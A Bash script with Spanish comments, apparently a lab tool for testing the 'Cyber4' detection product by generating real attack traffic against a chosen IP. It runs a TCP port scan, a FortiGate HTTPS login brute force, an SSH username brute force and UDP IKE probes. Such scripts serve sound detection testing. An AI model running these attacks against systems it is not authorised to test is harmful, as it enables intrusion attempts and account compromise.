#!/usr/bin/env bash
# ===========================================================================
#  Cyber4 · Laboratorio de ataque REAL (no simulado)
# ===========================================================================
#  Genera tráfico de ataque real contra TU PROPIO equipo de laboratorio para
#  que el equipo lo registre y lo reenvíe por syslog a Cyber4, que lo detecta
#  en vivo. Usa solo herramientas nativas de macOS (bash, curl, ssh, nc).
#
#  ⚠️  USO AUTORIZADO ÚNICAMENTE: ejecútalo solo contra equipos que te
#      pertenecen o para los que tienes permiso explícito. Es un lab propio.
#
#  Uso:   bash atacar.sh <IP_OBJETIVO> [tipo]
#         tipo = scan | vpnbrute | sshbrute | ikeprobe | todo   (def: todo)
#
#  Antes: en el equipo objetivo, reenvía syslog a la IP de tu Mac (ver
#         configurar_syslog.md) y arranca el receptor Syslog en Cyber4.
# ===========================================================================
set -u
OBJ="${1:-}"
TIPO="${2:-todo}"
[ -z "$OBJ" ] && { echo "Uso: bash atacar.sh <IP_OBJETIVO> [scan|vpnbrute|sshbrute|ikeprobe|todo]"; exit 1; }

c(){ printf "\033[1;36m[*]\033[0m %s\n" "$*"; }
ok(){ printf "\033[1;32m[+]\033[0m %s\n" "$*"; }

# ---------------------------------------------------------------- 1) ESCANEO DE PUERTOS (recon)
escaneo(){
  c "Escaneo de puertos TCP contra $OBJ (reconocimiento → T1046/T1595)"
  local abiertos=0
  for p in 21 22 23 25 53 80 110 143 443 445 500 1723 3389 4500 8080 8443 8291; do
    if (exec 3<>"/dev/tcp/$OBJ/$p") 2>/dev/null; then
      ok "puerto $p ABIERTO"; abiertos=$((abiertos+1)); exec 3>&- 2>/dev/null
    fi
  done
  c "Escaneo terminado · $abiertos puertos abiertos. El firewall debe registrar el barrido."
}

# ---------------------------------------------------------------- 2) FUERZA BRUTA VPN/ADMIN (FortiGate HTTPS)
vpnbrute(){
  c "Fuerza bruta de login HTTPS contra $OBJ (SSL-VPN / admin → T1110)"
  for i in $(seq 1 25); do
    curl -sk --max-time 4 "https://$OBJ/logincheck" \
      --data "username=admin&secretkey=Passw0rd$i&ajax=1" -o /dev/null \
      -w "  intento $i -> HTTP %{http_code}\n" 2>/dev/null || echo "  intento $i (sin respuesta)"
  done
  c "25 intentos fallidos enviados. El FortiGate registra 'login failed'."
}

# ---------------------------------------------------------------- 3) FUERZA BRUTA SSH (Aruba/ESXi/host)
sshbrute(){
  c "Fuerza bruta SSH contra $OBJ (usuarios inválidos → T1110)"
  for u in admin root manager cisco test backup oracle user1 svc hpadmin; do
    ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=3 \
        "$u@$OBJ" true 2>/dev/null
    echo "  intento usuario '$u'"
  done
  c "10 intentos de login SSH enviados. El equipo registra 'Failed/invalid user'."
}

# ---------------------------------------------------------------- 4) SONDEO IKE / IPsec (UDP 500/4500)
ikeprobe(){
  c "Sondeo IKE/IPsec a $OBJ UDP 500 y 4500 (→ escaneo VPN / negociación)"
  # paquete IKE mínimo (cookie iniciador) por nc UDP
  local pkt=$(printf '\x5c\x9a\x4f\x11\x00\x00\x00\x00\x00\x00\x00\x00')
  for n in $(seq 1 15); do
    printf '%s' "$pkt" | nc -u -w1 "$OBJ" 500  >/dev/null 2>&1
    printf '%s' "$pkt" | nc -u -w1 "$OBJ" 4500 >/dev/null 2>&1
    echo "  sonda IKE $n enviada"
  done
  c "Sondas IKE enviadas. El gateway registra negociaciones IKE fallidas."
}

echo "=============================================="
echo "  Cyber4 · ataque REAL de laboratorio -> $OBJ"
echo "  (solo equipos propios / autorizados)"
echo "=============================================="
case "$TIPO" in
  scan)     escaneo ;;
  vpnbrute) vpnbrute ;;
  sshbrute) sshbrute ;;
  ikeprobe) ikeprobe ;;
  todo)     escaneo; echo; ikeprobe; echo; vpnbrute; echo; sshbrute ;;
  *) echo "tipo no válido: $TIPO"; exit 1 ;;
esac
echo
ok "Listo. Revisa Cyber4 (Syslog en vivo): los incidentes deben aparecer en segundos."
